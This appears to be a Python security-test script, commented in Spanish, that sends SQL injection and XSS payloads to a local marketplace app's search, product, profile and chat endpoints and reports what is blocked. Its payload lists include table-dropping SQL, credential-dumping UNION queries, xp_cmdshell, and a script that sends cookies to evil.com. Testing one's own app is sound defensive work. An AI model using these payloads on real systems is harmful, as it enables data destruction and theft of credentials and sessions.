#!/usr/bin/env python3
"""
Script de pruebas de seguridad para el Marketplace
Prueba medidas contra SQL Injection y XSS
"""

import requests
import json
import time

# Configuración
BASE_URL = "http://localhost:5000"
FRONTEND_URL = "http://localhost:5173"

class SecurityTester:
    def __init__(self):
        self.session = requests.Session()
        self.access_token = None
        
    def login(self, username="testuser", password="Test123!"):
        """Iniciar sesión para obtener token"""
        try:
            response = self.session.post(f"{BASE_URL}/auth/login", json={
                "username": username,
                "password": password
            })
            
            if response.status_code == 200:
                data = response.json()
                if data.get('success'):
                    self.access_token = data['access_token']
                    print(f"✅ Login exitoso: {username}")
                    return True
                else:
                    print(f"❌ Login fallido: {data.get('error')}")
                    return False
            else:
                print(f"❌ Error en login: {response.status_code}")
                return False
        except Exception as e:
            print(f"❌ Error de conexión: {e}")
            return False
    
    def test_sql_injection_product_search(self):
        """Probar inyección SQL en búsqueda de productos"""
        print("\n🔍 Probando SQL Injection en búsqueda de productos...")
        
        if not self.access_token:
            print("❌ No hay token de acceso")
            return
        
        # Payloads de SQL Injection
        sql_payloads = [
            "'; DROP TABLE productos; --",
            "' OR 1=1 --",
            "' UNION SELECT * FROM usuarios --",
            "'; INSERT INTO productos VALUES (1, 'hack', 100); --",
            "admin'--",
            "1' OR '1'='1",
            "'; WAITFOR DELAY '00:00:05'--",
            "'; EXEC xp_cmdshell('dir'); --"
        ]
        
        headers = {"Authorization": f"Bearer {self.access_token}"}
        
        for payload in sql_payloads:
            try:
                response = self.session.get(
                    f"{BASE_URL}/productos/buscar?q={payload}",
                    headers=headers
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get('success') is False:
                        print(f"✅ Bloqueado: {payload[:30]}...")
                    else:
                        print(f"⚠️  Posible vulnerabilidad: {payload[:30]}...")
                else:
                    print(f"✅ Bloqueado (HTTP {response.status_code}): {payload[:30]}...")
                    
            except Exception as e:
                print(f"❌ Error probando payload: {e}")
    
    def test_xss_product_creation(self):
        """Probar XSS en creación de productos"""
        print("\n🎯 Probando XSS en creación de productos...")
        
        if not self.access_token:
            print("❌ No hay token de acceso")
            return
        
        # Payloads de XSS
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src=javascript:alert('XSS')></iframe>",
            "<svg onload=alert('XSS')>",
            "';alert('XSS');//",
            "<script>document.location='http://evil.com?cookie='+document.cookie</script>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<textarea onblur=alert('XSS')></textarea>"
        ]
        
        headers = {
            "Authorization": f"Bearer {self.access_token}",
            "Content-Type": "application/json"
        }
        
        for payload in xss_payloads:
            try:
                product_data = {
                    "nombre": f"Producto {payload[:20]}...",
                    "precio": 100,
                    "descripcion": payload,
                    "categoria": "Test",
                    "stock": 10
                }
                
                response = self.session.post(
                    f"{BASE_URL}/productos",
                    headers=headers,
                    json=product_data
                )
                
                if response.status_code == 201:
                    data = response.json()
                    if data.get('success'):
                        print(f"⚠️  XSS posiblemente ejecutado: {payload[:30]}...")
                    else:
                        print(f"✅ XSS bloqueado: {payload[:30]}...")
                else:
                    print(f"✅ XSS bloqueado (HTTP {response.status_code}): {payload[:30]}...")
                    
            except Exception as e:
                print(f"❌ Error probando XSS: {e}")
    
    def test_sql_injection_user_input(self):
        """Probar inyección SQL en campos de usuario"""
        print("\n👤 Probando SQL Injection en campos de usuario...")
        
        if not self.access_token:
            print("❌ No hay token de acceso")
            return
        
        # Payloads para campos de usuario
        user_payloads = [
            "admin' OR '1'='1",
            "'; DROP TABLE usuarios; --",
            "' UNION SELECT username,password FROM usuarios --",
            "admin'--",
            "1' OR '1'='1' --",
            "'; INSERT INTO usuarios VALUES ('hacker', 'pass'); --"
        ]
        
        headers = {
            "Authorization": f"Bearer {self.access_token}",
            "Content-Type": "application/json"
        }
        
        for payload in user_payloads:
            try:
                user_data = {
                    "fullName": payload,
                    "email": "test@test.com",
                    "phone": "123456789",
                    "address": "Test Address"
                }
                
                response = self.session.put(
                    f"{BASE_URL}/auth/profile",
                    headers=headers,
                    json=user_data
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get('success'):
                        print(f"⚠️  Posible vulnerabilidad en perfil: {payload[:30]}...")
                    else:
                        print(f"✅ Bloqueado en perfil: {payload[:30]}...")
                else:
                    print(f"✅ Bloqueado (HTTP {response.status_code}): {payload[:30]}...")
                    
            except Exception as e:
                print(f"❌ Error probando perfil: {e}")
    
    def test_xss_chat_message(self):
        """Probar XSS en mensajes del chat"""
        print("\n💬 Probando XSS en mensajes del chat...")
        
        if not self.access_token:
            print("❌ No hay token de acceso")
            return
        
        # Payloads de XSS para chat
        chat_xss_payloads = [
            "<script>alert('Chat XSS')</script>",
            "<img src=x onerror=alert('Chat XSS')>",
            "javascript:alert('Chat XSS')",
            "<iframe src=javascript:alert('Chat XSS')></iframe>",
            "<svg onload=alert('Chat XSS')>",
            "';alert('Chat XSS');//"
        ]
        
        headers = {
            "Authorization": f"Bearer {self.access_token}",
            "Content-Type": "application/json"
        }
        
        for payload in chat_xss_payloads:
            try:
                chat_data = {
                    "message": payload
                }
                
                response = self.session.post(
                    f"{BASE_URL}/chat/process",
                    headers=headers,
                    json=chat_data
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get('success'):
                        print(f"⚠️  XSS posiblemente ejecutado en chat: {payload[:30]}...")
                    else:
                        print(f"✅ XSS bloqueado en chat: {payload[:30]}...")
                else:
                    print(f"✅ XSS bloqueado (HTTP {response.status_code}): {payload[:30]}...")
                    
            except Exception as e:
                print(f"❌ Error probando chat XSS: {e}")
    
    def test_input_validation(self):
        """Probar validación de entrada"""
        print("\n✅ Probando validación de entrada...")
        
        if not self.access_token:
            print("❌ No hay token de acceso")
            return
        
        # Casos de prueba para validación
        test_cases = [
            {"nombre": "", "precio": 100, "expected": "Campo requerido"},
            {"nombre": "A" * 1000, "precio": 100, "expected": "Longitud excedida"},
            {"nombre": "Producto", "precio": -10, "expected": "Precio inválido"},
            {"nombre": "Producto", "precio": "abc", "expected": "Precio inválido"},
            {"nombre": "Producto", "precio": 100, "stock": -5, "expected": "Stock inválido"}
        ]
        
        headers = {
            "Authorization": f"Bearer {self.access_token}",
            "Content-Type": "application/json"
        }
        
        for i, test_case in enumerate(test_cases, 1):
            try:
                response = self.session.post(
                    f"{BASE_URL}/productos",
                    headers=headers,
                    json=test_case
                )
                
                if response.status_code == 400:
                    data = response.json()
                    if "error" in data.get("error", "").lower():
                        print(f"✅ Caso {i}: Validación correcta - {test_case['expected']}")
                    else:
                        print(f"⚠️  Caso {i}: Validación débil")
                else:
                    print(f"❌ Caso {i}: Validación falló")
                    
            except Exception as e:
                print(f"❌ Error en caso {i}: {e}")
    
    def run_all_tests(self):
        """Ejecutar todas las pruebas de seguridad"""
        print("🔒 INICIANDO PRUEBAS DE SEGURIDAD")
        print("=" * 50)
        
        # Intentar login
        if not self.login():
            print("⚠️  No se pudo hacer login, algunas pruebas pueden fallar")
        
        # Ejecutar pruebas
        self.test_sql_injection_product_search()
        self.test_xss_product_creation()
        self.test_sql_injection_user_input()
        self.test_xss_chat_message()
        self.test_input_validation()
        
        print("\n" + "=" * 50)
        print("🏁 PRUEBAS DE SEGURIDAD COMPLETADAS")
        print("\n📋 Resumen:")
        print("- ✅ = Bloqueado correctamente")
        print("- ⚠️  = Posible vulnerabilidad")
        print("- ❌ = Error en la prueba")

if __name__ == "__main__":
    tester = SecurityTester()
    tester.run_all_tests()
